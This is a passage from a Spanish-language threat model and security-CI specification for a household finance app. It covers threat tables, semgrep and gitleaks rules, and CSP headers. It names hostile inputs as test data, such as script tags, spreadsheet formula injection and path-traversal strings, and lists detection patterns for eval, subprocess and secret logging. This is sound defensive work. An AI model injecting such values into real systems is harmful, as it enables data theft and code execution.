| COM-D2 | Inyección de código a través de un perfil (etiquetas YAML, objetos Python, anclas, bombas, HTML/JS, fórmulas, caracteres de control) | M/A | El mismo cargador seguro y esquema estricto de PER-*: sin etiquetas, anclas, alias, claves repetidas ni directivas; profundidad 10, 2 000 escalares, 64 KiB; el esquema no tiene ningún campo para código, expresión regular, ruta ni URL, y nada se evalúa (las cabeceras se comparan literalmente); sin comentarios YAML; sin caracteres de control, bidireccionales ni invisibles (también escritos como escape); autoescape en pantalla y `protect` en exportaciones; nombre, descripción, entidad y documento estables en NFKC (salvo º, ª y …) y sin mezclar letras latinas con cirílicas o griegas; cualquier error inesperado del validador rechaza la entrada | `tests/community/test_injection.py` |
| COM-D3 | Salida de red no prevista o fuga de datos en la petición | B/A | Cliente propio `GuardedHttpClient` cuya única lista blanca es ese host (el de precios no lo alcanza, y este no alcanza a los proveedores): solo `https`, puerto 443, sin redirecciones, sin cookies, `trust_env=False`, User-Agent genérico, `GET` sin parámetros ni cuerpo; ningún ajuste, variable ni petición cambia la dirección; solo al pulsar (ni al arrancar ni programada); ruta POST de `admin` con CSRF | tests de egreso y de matriz de rutas |
| COM-D4 | Índice o ficheros que agotan recursos (tamaño, número, lentitud) | M/M | Índice ≤ 256 KiB y ≤ 500 entradas; perfil ≤ 64 KiB, meta ≤ 4 KiB, 16 MiB en total; cada fichero se pide con su tamaño declarado como máximo; 15 s por petición, 1 reintento, 120 s por comprobación; una sola a la vez | tests de límites |
| COM-D5 | `ref` del índice usado para construir una URL o una ruta (traversal) | M/A | Todos los `ref` se validan (`[a-z]{2}/[a-z0-9_-]{1,40}/[a-z0-9_-]{1,40}`, solo ASCII) antes de pedir nada; uno fuera del patrón o repetido rechaza el índice entero; en disco no hay ninguna ruta hecha con datos de la red: la caché es un único fichero | test con `../`, rutas absolutas, `%2e%2e`, Unicode parecido |
| COM-D6 | Descarga a medias o incoherente que rompe o envenena la caché | M/M | SHA-256 y tamaño iguales a los del índice (integridad de la transferencia, **no** autenticidad); la caché se escribe en un temporal 0600 y se sustituye con un `replace` atómico (carpeta 0700, sin enlaces); un fallo de la comprobación no toca nada; una entrada rechazada no se ofrece, se cuenta y conserva la copia anterior que sí pasó | tests de fallo |
| COM-D7 | Fichero de caché manipulado en `/data` (o restaurado de otra versión) | B/M | Al leerlo se valida cada entrada otra vez como si acabara de descargarse; lo que no pasa no se ofrece. Se lee al usar el catálogo por primera vez, no al arrancar (el tamaño lo decide el origen y no debe retrasar un reinicio) | test |
| COM-D8 | Un perfil descargado se propone para los ficheros de otra entidad | B/M | Se rechaza si se propondría para la muestra de **otro** `ref` de la imagen (misma función que CI) | `tests/community/test_fetch.py` |

**Riesgos residuales** (aceptados con la opción A):

- Quien controle la cuenta o el repositorio de GitHub puede publicar un perfil válido pero
  engañoso (signos cambiados, comisiones como aportaciones, nombre de una entidad con letras
  parecidas). Las comprobaciones no leen intenciones: lo frena que entra sin verificar y que
  alguien debe mirar su vista previa. Los cruces de `match` entre dos perfiles que no están en la
  imagen solo los comprueba CI (las muestras no se descargan).
- Un nombre escrito entero en cirílico o griego que imite a uno latino no se detecta.
- El SHA-256 del índice viene del mismo sitio que los ficheros: no prueba quién los publicó.
- GitHub guarda en caché los ficheros en bruto unos minutos: tras publicar, el índice y los
  ficheros pueden no casar y alguna entrada sale rechazada hasta la siguiente comprobación; y un
  perfil retirado puede seguir viéndose ese tiempo. Retirarlo del índice lo quita de la caché al
  comprobar, pero no de las instalaciones que ya lo añadieron.
- GitHub ve la dirección IP desde la que se pulsa el botón.
- **Se comprueba en el repositorio público al publicar**: que la dirección sea la real, el TLS con
  GitHub, el comportamiento de su caché y que los ajustes de `docs/RELEASE.md` estén puestos. Si el nombre
  `searotor/caudal` no lo controlase el mantenedor, quien lo tuviera publicaría el catálogo:
  confirmar la constante es condición para publicar una versión.

### 4.13 Ingresos, gastos y categorización (ampliación del 2026-12-20)

Caudal pasa a importar y clasificar los movimientos de cuenta corriente (ingresos y gastos) con
categorías y **reglas literales** de categorización, para calcular la capacidad de ahorro mensual.
Son los datos más sensibles de la aplicación (§1).

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| INC-T1 | **Un tercero controla el concepto y la contraparte**: cualquiera puede hacer una transferencia de 0,01 al usuario con un concepto como `<script>…`, `=HYPERLINK(…)` o texto bidi; el fichero del banco es legítimo pero su contenido no. Lo mismo con los textos de reglas y categorías que escribe el usuario | A/A (crítico en Ingress, WEB-E1) | Descripciones, contrapartes, valores de reglas y nombres de categoría se tratan como entrada hostil aunque el fichero sea auténtico: normalización y controles (SUB-T6), límites de SPEC (`description` ≤ 200, `counterparty` ≤ 120, regla ≤ 100), autoescape (WEB-T1), prefijo `'` en exportaciones (LCE-T2), nunca en atributos `hx-*` ni en JSON sin `tojson` | test con conceptos hostiles en todas las vistas, fragmentos, `.json` y exportaciones | 3/5 |
| INC-I1 | Las descripciones y contrapartes revelan datos de categoría especial (salud, religión, sindicato, política) o de terceros (nombres, IBAN de contrapartes) | A/A | Minimización: descripción y contraparte normalizadas y truncadas (SPEC: ≤ 200 y ≤ 120); un IBAN dentro de la contraparte o la descripción se enmascara a sus 4 últimos caracteres al importar (D-18); nunca en logs (LCE-I4), MQTT, `audit_log` ni en la portada (`guest`); visibles para `viewer` y `admin` | test; revisión | 3 |
| INC-D1 | Coste de evaluación de las reglas (muchas reglas × muchas filas × dos campos) que bloquea la importación o la aplicación en lote | M/M | Solo `equals`, `starts_with`, `contains` sobre texto normalizado (sin regex, PER-D2). Límite **más restrictivo que SPEC** (2 000 reglas): **≤ 500 reglas** activas, salvo que una prueba de rendimiento en el equipo de referencia demuestre que 2 000 × 100 000 filas × 2 campos × 200 caracteres cabe en el presupuesto de la importación (SPEC §12); en cualquier caso, la evaluación corre con tiempo máximo y una a la vez, y las reglas `equals` se resuelven por diccionario (coste constante) | test de rendimiento con el máximo | 3 |
| INC-I2 | Las reglas (con nombres de comercios o personas) se comparten o exportan sin darse cuenta | M/M | Las reglas no forman parte de los perfiles de importación (PER-T4); si se exportan, pasan por el detector de datos personales de PER-I1 con confirmación | test | 3 |
| INC-T2 | Una regla mal hecha o una aplicación en lote masiva por error reclasifica gastos como movimientos internos y falsea la capacidad de ahorro | M/M | Reglas solo locales, creadas por `admin`; nunca sobrescriben una categoría manual; la aplicación en lote muestra antes cuántos movimientos cambian por categoría y se registra en `audit_log` (recuento, sin textos); las categorías no alteran FIFO, TWR ni XIRR (solo las estadísticas de ingresos y gastos) | test | 3 |
| INC-E1 | Un `viewer` crea o modifica categorías o reglas | B/M | Crear, editar y aplicar reglas o recategorizar = `A` (WEB-E2) | test | 3/5 |
| INC-T3 | **Conversión masiva por error** (fase 7, SPEC §6.6): «Aceptar todas las propuestas sin ambigüedad» convierte cientos de ingresos y gastos en traspasos o borra líneas (`charge`), y falsea ahorro, saldos y TWR del hogar | M/A | El detector solo propone; aceptar es una acción explícita de `admin` (POST con CSRF), ≤ 500 por llamada y ≤ 5 000 por lote; toda decisión aplicada queda en `movement_match` con `original` y se deshace exactamente (propiedad probada columna a columna); revertir el lote deshace lo que creó; la pantalla avisa antes de un `ignore` (el saldo cambia); `audit_log` `match.*` con ids | test de propiedades (aplicar + deshacer = identidad); test de reversión | 7 |
| INC-T4 | **Propuestas falsas por coincidencia de importes**: dos movimientos ajenos con el mismo importe en ≤ 5 días (o un tercero que hace una transferencia del importe exacto, INC-T1) se proponen como traspaso o como cargo de una compra | M/M | Importe exacto, misma divisa, cuentas distintas, ventana de 5 días, unicidad en los dos sentidos (si hay más de un candidato, «ambigua» y sin propuesta), elegibilidad cerrada (sin categoría manual de ingreso o gasto, sin pareja, sin conciliación); la vista previa y la pantalla muestran las dos patas con cuenta, fecha, importe y descripción antes de aceptar; descartar se recuerda | test de cada condición de §6.6.1 y del ejemplo de §6.6.7 | 7 |
| INC-T5 | Claves `MatchKey` manipuladas por el cliente o carreras entre la vista previa y la confirmación: tocar movimientos no elegibles, ya emparejados o de otra correspondencia, absorber líneas guardadas desde una importación, o aplicar dos veces la misma pata | M/A | `parse_match_key` con forma fija acotada (`m` ≤ 15 dígitos, `r` ≤ 6.9 dígitos, ≤ 80 caracteres) → 400; en cada escritura se revalida en `BEGIN IMMEDIATE` la elegibilidad y la relación en el servidor (la acción del cliente solo se compara, `E_MATCH_STALE`); en la importación, al menos un lado es fila del fichero y la operación de un `charge` siempre está guardada (las líneas absorbidas desde una importación son siempre filas del fichero); firma de los lados guardados ligada a la aceptación; `E_BATCH_HAS_MATCHES` y `E_MOVEMENT_HAS_MATCH` protegen las dependencias | test de claves mal formadas, de cambios concurrentes y de reversión con dependencias | 7 |
| INC-E2 | Un `guest` ve descripciones e importes de la pantalla «Posibles traspasos» o un `viewer` aplica, descarta o deshace correspondencias | B/A | `GET /transfers/candidates` = `V` (también el fragmento HTMX), los `POST` = `A` con CSRF; `MatchService` repite `require_viewer`/`require_admin` | test parametrizado de niveles (§9) | 7 |
| INC-D2 | **Coste de los informes y de la previsión** (fase 8a, SPEC §5.8.3, §5.8.4, §5.11, §5.12 y §14.1 n.º 15): un fichero hostil con miles de contrapartes distintas, o un historial grande, hace que cada carga de un informe, de la detección de recurrentes, de la pantalla de enlaces o del filtro `cp` de la lista de movimientos (nivel `viewer`) recorra todo el historial o una combinación grupos × meses; las escrituras (aceptar propuestas, aplicar enlaces) repiten ese cálculo dentro de `BEGIN IMMEDIATE` | M/M | Ventanas máximas (`range` ≤ 3 660 días, serie ≤ 120 meses, mapa de calor ≤ 24 meses, enlaces ≤ 731 días, `cp` con intervalo obligatorio ≤ 3 660 días); `RECUR_SCAN_MAX`, `LINK_SCAN_MAX` y `MATCH_PAIR_BUDGET` con aviso de truncado; ≤ 50 cuentas, 20 titulares y 200 categorías por filtro; ≤ 500 enlaces por petición; cálculo O(n log n) de los enlaces. Además (§8.10, corregido el 2026-12-22): coste lineal en «fijos y variables» (F9-M1), carga acotada al periodo y topes aplicados en la consulta (F9-B1) y revalidación de los enlaces en una sola carga (F9-B2) | test de rendimiento con 100 000 movimientos de contrapartes distintas (cada informe < 1 s) y con 500 enlaces aplicados | 8a |
| INC-I3 | **Claves de contraparte** (SPEC §5.11, §14.1 n.º 14): el texto de una contraparte o de un concepto viaja en URLs (`cp`), queda en `planned_item` o en `forecast_dismissal`, o la clave permite recuperar el texto | M/M | `cp_key = HMAC-SHA256(secret.key, "cp\0" ‖ normalizado)` (o `"desc\0"`), 64 hex; las URLs, `planned_item.counterparty_key`, `forecast_dismissal.group_key` y el `audit_log` solo llevan la clave o ids; CHECK de forma (64 hex) en BD y patrón `^[0-9a-f]{64}$` en la consulta; la query string no se registra. Riesgo residual: con `secret.key` y las URLs (historial, `Referer` bloqueado por `no-referrer`) se puede probar un diccionario de textos, pero `secret.key` está en el mismo `/data` que la base de datos, que ya contiene los textos. La misma `secret.key` firma también los tokens CSRF, con separación de dominio por prefijo (F9-I1) | test con dos claves; test de `href` con centinelas | 8a |
| INC-T6 | **Previsión aceptada por error** (SPEC §14.1 n.º 16): «Aceptar todas las propuestas sin ambigüedad» enlaza cientos de movimientos con partidas, o una propuesta recurrente falsa (INC-T1, INC-T4: un tercero que paga el mismo importe cada mes) se convierte en partida y desplaza la previsión y los gastos fijos | M/M | Nada se crea ni se enlaza sin acción explícita de `admin` (POST con CSRF); ≤ 500 enlaces por petición, calculados de nuevo dentro de la transacción; cada enlace revalida las condiciones 1–5 de §5.8.4 y la ocurrencia en el servidor (`E_LINK_STALE`, `E_LINK_NOT_ELIGIBLE`); aceptar una propuesta exige que el grupo siga proponiéndose (`E_PROPOSAL_STALE`); deshacer deja el par descartado; los enlaces no cambian ninguna columna de `movement`; `audit_log` `forecast.*` con ids y recuentos | test de aplicar y deshacer; test de cada condición | 8a |
| INC-E3 | Un `guest` ve informes, previsión, calendario o exportaciones (páginas, fragmentos HTMX, `.json`, descargas o las redirecciones 308 de `/planned-expenses*` y `/liquidity`), o un `viewer` crea partidas, acepta propuestas o aplica enlaces | B/A | `/reports*` y `/forecast*` (incluidas las 308) = `V`; todos los `POST` = `A` con CSRF; `ForecastService` y `ReportsService` repiten `require_viewer`/`require_admin`; la 308 usa un destino fijo con el prefijo de Ingress validado por `valid_ingress_path` (no es una redirección abierta); los `POST /planned-expenses*` retirados devuelven 404 | test parametrizado de niveles (§9) | 8a |
| INC-D3 | Sugerencias de categoría y bandeja «Por revisar»: el modelo local se entrena y puntúa en el proceso web y podría costar CPU o sacar textos de la máquina | M/M | Modelo en memoria, sin red ni ficheros; entrenamiento y pendientes acotados (`MAX_TRAINING`, `MAX_PENDING`), caché por generación, asignar puntúa un solo movimiento. En `setting` solo se guarda si están activadas (`category_suggestions`, va en la exportación). Lectura `V`, escritura `A`, `guest` nada | `tests/api/test_category_suggestions.py`, `tests/api/test_rc3_round2.py` | 1.0 |
| INC-T7 | Reglas de retención por país o cuenta manipuladas o sin límite: cifras fiscales falsas o coste | B/M | Solo `admin` con CSRF; país `^[A-Z]{2}$`, porcentajes 0 a 100, importes acotados, tramos y reglas con tope (`BRACKETS_MAX`, `RULES_MAX` = 200); auditadas. Las reglas van en la exportación de datos (texto protegido con `csv_safe`) | `tests/api/test_taxes_interest.py`, `tests/api/test_rc3_round1.py` | 1.0 |
| INC-T8 | Cifras tecleadas «según el banco» que sustituyen posiciones sin rastro | B/M | Instantánea de posiciones manual aparte (no toca el libro), una por cuenta y día, solo `admin` con CSRF, auditada con ids y recuentos | `tests/api/test_rc3_round1.py` | 1.0 |

### 4.14 Copia cifrada y restauración desde la pantalla (1.1, etapa 5)

Dos fronteras: el fichero sale de la máquina del usuario (lo puede tener cualquiera) y el fichero que entra puede estar
preparado por alguien que conoce el formato y la contraseña. Tras restaurar, su contenido manda en la instalación.

| Id | Amenaza | P/I | Mitigación | Verificación |
| --- | --- | --- | --- | --- |
| BAK-I1 | Quien consigue el fichero lee los datos o las claves | M/A | AES-256-GCM con clave de Argon2id (64 MiB, 3 pasadas), sal nueva en cada copia, contraseña de 12 caracteres con la política de Caudal. Solo la cabecera va en claro. | `test_format.py` |
| BAK-T1 | Cambiar, cortar, mover, repetir o añadir bloques | M/A | Nonce con número de bloque y marca del último; cabecera autenticada; SHA-256 por fichero. Nada se usa sin autenticar. | `test_format.py`, `test_hostile.py` |
| BAK-D1 | Cabecera con un coste que agota la memoria, índice o base de datos enormes | M/M | Parámetros acotados antes de derivar, índice de 16 KiB, base de 4 GiB, trozos de 8 MiB, espacio libre comprobado, una tarea a la vez. | `test_format.py`, `test_routes.py` |
| BAK-D2 | Copia pequeña y válida cuya base de datos pide gigabytes al abrirla: esquema larguísimo, valores de decenas de MB, millones de filas | M/M | La base recibida se comprueba y se pone al día en un proceso aparte, con 768 MiB de memoria, 256 MiB para SQLite y media hora de tope: si se agota, se rechaza la copia y Caudal sigue. Dentro, sentencias de más de 100 000 bytes u objetos de más se rechazan sin leerlos, y se miran en SQL, antes de cargar nada, el largo de todos los valores de todas las tablas (4096 bytes, con excepciones cerradas) y el número de usuarios y ajustes. | `test_bombs.py` (mide el pico), `test_lengths.py` |
| BAK-E1 | Base válida con disparador, vista, tabla o índice de más, o regla cambiada | M/A | Esquema idéntico al que crean las migraciones en esa revisión, comprobado antes que nada; apertura de solo lectura, defensiva, con esquema no fiable y sin vistas ni disparadores. Solo se escribe después en una base que ha pasado esa comprobación, y ahí el esquema ya es de confianza. | `test_hostile.py` |
| BAK-E2 | Contenido que deja sin administrador, o hash de contraseña con un coste enorme | M/A | Se exige un administrador que pueda entrar, al abrir la copia y otra vez al confirmar, y a su contraseña inicial, si es la que tiene, le ha de quedar más de una hora; coste de cada hash acotado; en Home Assistant siguen los administradores de la opción y quien restaura. | `test_hostile.py`, `test_roundtrip.py` |
| BAK-E3 | Un usuario sin permiso crea, descarga o restaura | M/A | Solo administradores; crear y confirmar exigen contraseña reciente o confirmación escrita; CSRF; lo recibido es de quien lo envió. | `test_routes.py` |
| BAK-T2 | Restaurar encima de datos | M/A | Se comprueba al empezar, al confirmar y en el arranque, con la misma lista de tablas que el borrado total (`app/db/user_data.py`). | `test_routes.py`, `test_user_data.py` |
| BAK-T3 | Un corte deja una mezcla | M/A | Diario con renombrados; el arranque sigue o vuelve atrás. | `test_cut.py`, `test_process.py` |
| BAK-D3 | La instalación restaurada agota la memoria al arrancar y el contenedor se reinicia sin fin | M/M | `restore/starts` cuenta los arranques, escrito antes de abrir la base; tras tres sin atender peticiones vuelve la instalación anterior. Uno o dos cortes de luz siguen adelante. | `test_cut.py`, `test_process.py` |
| BAK-I4 | Una copia que empieza durante el borrado total conserva los datos borrados | B/M | El borrado reserva el turno: crear, subir y restaurar responden `E_BACKUP_BUSY`. La copia ya hecha se borra después de los datos; si el borrado falla, se queda. | `tests/api/test_wipe_household.py` |
| BAK-S1 | Probar contraseñas contra una copia subida | B/M | Espera creciente tras cada fallo y el mismo límite de Argon2id que el inicio de sesión. Quien tiene el fichero prueba fuera de Caudal: lo frena Argon2id. | `test_routes.py` |
| BAK-R1 | No queda constancia de quién restauró, o el número anotado señala a otro usuario | B/M | `backup.restore` en la auditoría de la base restaurada, y `RESTORE_READY` en el registro, con tipo e id de quien restaura. En Home Assistant el id de la auditoría es el que tiene en la base restaurada, donde siempre está. En modo independiente, si llegan los usuarios de la copia, el id es el de la instalación sustituida y la entrada lleva `actor_of=previous_installation`. El registro lleva siempre el id de la instalación sustituida. | `test_routes.py` |
| BAK-I2 | Contraseña, claves o motivo del fallo en registros, auditoría o temporales | M/A | Un solo mensaje para contraseña y daño; el motivo, palabra cerrada, solo al registro; temporales borrados al acabar o en una hora. | `test_routes.py` |
| BAK-I3 | Ficheros restaurados legibles por otros | M/A | `0600` en la base y las claves, también en las que se quedan. | `test_key_files.py` |

**Lo que queda.** Con la contraseña y el fichero, una copia preparada puede traer cifras falsas, otros usuarios o claves
conocidas por quien la hizo: es lo que significa restaurarla. La pantalla enseña antes a todos los que administrarán. Durante la
comprobación, la base de datos sin cifrar está en `/data/tmp`, como la viva en `/data`. Los nombres de host de la copia no
se usan. Una copia grande y legítima puede necesitar más memoria de la que tiene el contenedor: la restaurada no llega
a arrancar y vuelve la anterior.

## 5. Configuración de CI de seguridad (especificación; el workflow se escribe en la fase 1)

### 5.1 Cuándo se ejecuta cada herramienta

| Herramienta | pre-commit local | PR / push | Nocturno | Release |
| --- | --- | --- | --- | --- |
| ruff (incluye `S`) | sí | sí | — | — |
| bandit | — | sí | — | — |
| semgrep | — | sí | — | — |
| pip-audit | — | sí | sí | sí |
| gitleaks | sí (staged) + hook de lista de términos | sí (historial completo, `fetch-depth: 0`) | — | — |
| Trivy fs / config | — | sí | — | — |
| Trivy image | — | sí (si cambia `docker/`, `addon/` o dependencias) | sí (última imagen publicada) | sí |
| hadolint, zizmor, actionlint | — | sí | — | — |
| Validación de perfiles comunitarios (esquema, detector de datos personales, extensiones, especificidad de `match`, cruce con muestras ajenas, DCO; §4.12) | sí (hook de `private/denylist.txt` también sobre la carpeta) | sí (si cambia la carpeta comunitaria o el esquema) | — | — |
| SBOM + firma + procedencia | — | — | — | sí |

Reglas generales: todos los trabajos con `permissions: contents: read` salvo el de release
(`packages: write`, `id-token: write`, `attestations: write`); acciones fijadas por SHA;
`actions/checkout` con `persist-credentials: false`. Cualquier excepción (`# noqa: S…`, `# nosec`,
`# nosemgrep`, `--ignore-vuln`, `.trivyignore`) exige comentario con motivo y fecha de revisión y
la aprobación del agente `seguridad`; se listan en §9.

### 5.2 ruff (`pyproject.toml`)

```toml
[tool.ruff]
target-version = "py312"

[tool.ruff.lint]
select = ["E", "F", "W", "I", "B", "UP", "S", "BLE", "DTZ", "PTH", "RUF", "T20", "G", "LOG", "TID"]
# Sin "ignore" global para reglas S.

[tool.ruff.lint.per-file-ignores]
"tests/**" = ["S101", "S105", "S106"]   # assert y contraseñas de prueba inventadas
"demo/**"  = ["S311", "S101", "T20"]    # random no criptográfico, assert y print en el generador de datos inventados

[tool.ruff.lint.flake8-tidy-imports.banned-api]
"pickle".msg = "Prohibido: deserialización insegura"
"marshal".msg = "Prohibido"
"shelve".msg = "Prohibido"
"xml.etree.ElementTree".msg = "Usa defusedxml.ElementTree"
"xml.dom.minidom".msg = "Usa defusedxml.minidom"
"xml.sax".msg = "Usa defusedxml.sax"
"yaml.load".msg = "Usa el cargador seguro de perfiles"
"requests".msg = "Usa GuardedHttpClient de app/prices"
"urllib.request".msg = "Usa GuardedHttpClient de app/prices"
```

`T20` prohíbe `print`; `G`/`LOG` evitan formateo en llamadas de log; `DTZ` exige fechas con zona.

ruff (y mypy) se aplican también a `demo/`: `demo/generate.py` es un script de línea de órdenes que
usa `print` para informar, `assert` para comprobar su propia salida y `random` con semilla fija,
de ahí `T20`, `S101` y `S311` en `per-file-ignores`. El resto de reglas `S` sigue activo en
`demo/`. bandit y semgrep excluyen `demo/` y `tests/`.

### 5.3 bandit

`bandit -r app -c pyproject.toml -f sarif -o bandit.sarif --severity-level low --confidence-level low`
con `[tool.bandit] exclude_dirs = ["tests", "demo"]` y sin `skips`. El trabajo falla con
cualquier hallazgo de severidad media o alta; los de severidad baja se revisan a mano en el PR.

### 5.4 semgrep

`semgrep scan --error --metrics=off --sarif -o semgrep.sarif` con:

- Registro: `p/python`, `p/secrets`, `p/owasp-top-ten`, `p/dockerfile`, `p/github-actions`,
  `r/python.fastapi`, `r/python.jinja2`,
  `r/python.sqlalchemy`, `r/python.lang.security`. **Verificar** si existe `p/fastapi` como
  ruleset publicado; si existe, añadirlo.
- Reglas propias en `.semgrep/caudal.yml` (se escriben con el primer workflow):
  - `caudal.no-stdlib-xml` y `caudal.yaml-safe` **no se duplican en semgrep**: las cubren ruff
    (`banned-api` TID251 para `xml.*` y `lxml.etree`, y S506 para `yaml.load`) y bandit (B313-B320,
    B405-B410, B506), que se ejecutan en CI sobre `app` y fallan el build.
  - `caudal.no-jinja-safe`: `|safe`, `Markup(`, `autoescape=False`, `{% autoescape false %}`.
  - `caudal.no-sql-format`: `text(f"...")`, `text("..." % ...)`, `text("...".format(...))`, `execute(f"...")`.
  - `caudal.http-only-in-prices`: `httpx`, `aiohttp`, `socket`, `urllib3`, `paho.mqtt` fuera de
    `app/prices/` (cliente `GuardedHttpClient`) y de `app/ha/`. Dentro de `app/ha/`, solo dos
    salidas permitidas, cada una en un único módulo: el cliente MQTT y la consulta
    `GET http://supervisor/services/mqtt` (URL literal constante). Una segunda regla,
    `caudal.supervisor-only-literal`, falla si en `app/ha/` hay una petición HTTP cuya URL no sea
    exactamente esa constante, si `SUPERVISOR_TOKEN` se lee fuera de ese módulo o si aparece
    cualquier URL `http://supervisor/core/...` (D-15 a: sin acceso a la API de Core).
  - `caudal.no-float-money`: `float(` en `app/core/calc/` (lo exige SPEC §5.1), `app/imports/`, `app/prices/` y `app/db/`.
  - `caudal.no-user-path` (implementada): `open(`, `os.open(`, `Path(` y `os.path.join(` con un parámetro de
    función como argumento. Excepciones cerradas: `app/db/datadir.py` y `app/imports/tmpfiles.py`
    (excluidos en la regla) y las líneas con `nosemgrep` justificado. Fixtures en `tests/semgrep/caudal.py`.
  - `caudal.no-sensitive-log`: llamadas `logger.*`/`log.*` con argumentos de nombres `amount`, `units`, `price`, `iban`, `holder`, `name`, `filename`, `headers`, `row`, `cell`, `description`, `concept`, `counterparty`, `category`, `rule`, `remote_user`.
  - `caudal.no-secret-log`: llamadas de log, `audit_log` o excepciones con variables `api_key`, `token`, `secret`, `password`, `authorization`, o con la URL de una petición de `GuardedHttpClient` sin pasar por su función de redacción.
  - `caudal.no-dynamic-provider`: `importlib`, `importlib.metadata.entry_points`, `__import__`, `pkgutil` y `runpy` en `app/` (PRE-E2).
  - `caudal.require-level`: decoradores de ruta FastAPI sin la dependencia `require_level(...)` (refuerza el test de WEB-E2).
  - `caudal.no-eval`: `eval`, `exec`, `compile`, `__import__` dinámico, `subprocess`, `os.system`.
  - `caudal.htmx-no-eval` (sobre plantillas): atributos `hx-on`, `js:` en `hx-vals`/`hx-headers`, `x-html` de Alpine.
  - `caudal.no-format-user-template`: `.format(`/`.format_map(` sobre variables que no sean literales.

### 5.5 pip-audit

```
uv export --frozen --no-emit-project --format requirements-txt > /tmp/req.txt
pip-audit -r /tmp/req.txt --require-hashes --strict --vulnerability-service osv --desc on
```

Falla con cualquier vulnerabilidad conocida. `--ignore-vuln <ID>` solo con entrada en §9 y fecha
de caducidad. Se ejecuta también cada noche para detectar CVE nuevas sin cambios de código.

### 5.6 gitleaks

- CI: `gitleaks git --redact --verbose --report-format sarif --report-path gitleaks.sarif .`
  sobre el historial completo (`fetch-depth: 0`). Pre-commit: `gitleaks protect --staged --redact`
  (alias heredado; equivalente a `gitleaks git --pre-commit --staged` en ≥ 8.19).
- `.gitleaks.toml` con `[extend] useDefault = true` y reglas propias:
  - `iban`: `\b[A-Z]{2}\d{2}(?:[ ]?[A-Z0-9]{4}){3,7}(?:[ ]?[A-Z0-9]{1,3})?\b` (con `allowlist` para el formato inventado que use la demo, que debe usar IBAN con dígito de control inválido y prefijo reservado, p. ej. `XX00`).
  - `es-dni-nie`: `\b[XYZ]?\d{7,8}[A-HJ-NP-TV-Z]\b`.
  - `pan`: secuencias de 13–19 dígitos (validación Luhn en el hook local, gitleaks no la hace).
- Hook local adicional (no versionado su contenido): compara el diff preparado con
  `private/denylist.txt` (insensible a mayúsculas y acentos). El script del hook sí se versiona;
  la lista no.

### 5.7 Trivy y SBOM

- `trivy fs --scanners vuln,secret,misconfig --severity HIGH,CRITICAL --exit-code 1 .`
- `trivy config --severity MEDIUM,HIGH,CRITICAL --exit-code 1 docker/ addon/`
- `trivy image --scanners vuln,secret --severity HIGH,CRITICAL --exit-code 1 --ignore-unfixed <imagen>`
  (las no corregidas se informan pero no bloquean; se revisan en §9).
- SBOM: `trivy image --format cyclonedx --output sbom.cdx.json <imagen>` en cada release;
  adjuntado a la release y atestado con `cosign attest --type cyclonedx`; firma de la imagen con
  `cosign sign` keyless y `actions/attest-build-provenance`.
- `hadolint docker/Dockerfile addon/Dockerfile` (fallo en `warning`).
- `zizmor .github/workflows` y `actionlint`.

### 5.8 Comprobaciones propias en pytest (forman parte del CI de seguridad)

- Cabeceras exactas de §6 por modo (Ingress e independiente) en rutas HTML, HTMX, JSON, estáticos y exportación.
- Todas las rutas registradas en FastAPI declaran autenticación y nivel (`P`, `G`, `V`, `A`, `A+R` de SPEC §9); las únicas públicas son `/login` y `/setup` (solo modo independiente), los estáticos y `/healthz` (solo desde loopback o el proxy, sin datos). Test parametrizado ruta × nivel (`guest`, `viewer`, `admin`, sin identidad) y test de centinelas para `guest` (WEB-E2, WEB-I4).
- Claves de API centinela no aparecen en logs, `audit_log`, exportaciones ni respuestas (PRE-I2).
- Configuración de arranque del modo independiente por `CAUDAL_TLS`: en `off`, un `Host` distinto de loopback → 400; en `proxy`, petición que no viene de `CAUDAL_TRUSTED_PROXIES` o sin `X-Forwarded-Proto: https` → 400; `proxy` sin lista y `cert` sin certificado válido no arrancan (§6.2).
- Ninguna ruta acepta `PUT`, `PATCH` ni `DELETE`; todo `POST` exige token CSRF válido.
- `docs_url`, `redoc_url` y `openapi_url` desactivados (`/docs` y `/openapi.json` → 404).
- Valores centinela de la demo no aparecen en logs (LCE-I1).
- ~~`openpyxl.xml.DEFUSEDXML is True`~~ (ya no aplica: `openpyxl` retirado).
- Ficheros hostiles generados en el test (no binarios versionados): XXE, bomba ZIP, bomba YAML, HTML con scripts, CSV con fórmulas.

## 6. Política de cabeceras HTTP, CSP y cookies

### 6.1 Cabeceras comunes (todas las respuestas)

| Cabecera | Valor literal |
| --- | --- |
| `X-Content-Type-Options` | `nosniff` |
| `Referrer-Policy` | `no-referrer` |
| `Cross-Origin-Resource-Policy` | `same-origin` |
| `Permissions-Policy` | `accelerometer=(), camera=(), display-capture=(), geolocation=(), gyroscope=(), hid=(), magnetometer=(), microphone=(), midi=(), payment=(), serial=(), usb=(), xr-spatial-tracking=()` |
| `X-XSS-Protection` | `0` |
| `Content-Type` | siempre con `charset=utf-8` en texto (`text/html; charset=utf-8`, `application/json`) |
| `Server` | no se emite (uvicorn `--no-server-header`); sin `X-Powered-By` ni versiones |

Respuestas dinámicas (HTML, fragmentos HTMX, JSON, exportaciones):
`Cache-Control: no-store` y `Pragma: no-cache`.
Estáticos con nombre con hash: `Cache-Control: public, max-age=31536000, immutable`.
Exportaciones: `Content-Disposition: attachment; filename="caudal-export-AAAAMMDD.csv"` (nombre
generado por el servidor, nunca a partir de datos del usuario).

### 6.2 Content-Security-Policy

`{nonce}` es un valor aleatorio de 128 bits (`secrets.token_urlsafe(16)`) nuevo en cada respuesta
HTML, aplicado a cada `<script src>` y `<link rel="stylesheet">` propio. No hay scripts ni estilos
en línea.

**Modo Ingress (add-on):**

```
Content-Security-Policy: default-src 'none'; script-src 'nonce-{nonce}'; style-src 'nonce-{nonce}'; img-src 'self'; font-src 'self'; connect-src 'self'; form-action 'self'; frame-ancestors 'self'; frame-src 'none'; worker-src 'none'; manifest-src 'none'; object-src 'none'; base-uri 'none'
X-Frame-Options: SAMEORIGIN
```

Motivo de `frame-ancestors 'self'`: Ingress sirve el panel bajo el **mismo origen** que el
frontend de HA (`/api/hassio_ingress/<token>/`), que lo incrusta en un iframe. `'self'` es el
origen de HA, así que basta y no hace falta conocer el host de HA. `script-src` y `style-src` van solo con nonce
(sin `'self'`) porque `'self'` incluiría las rutas de HA y de los demás add-ons, y CSP no
permite limitar `'self'` a una ruta de forma fiable (las fuentes con ruta se ignoran tras una
redirección). Con nonce, ni una inyección de HTML puede cargar hojas de estilo ajenas (exfiltración
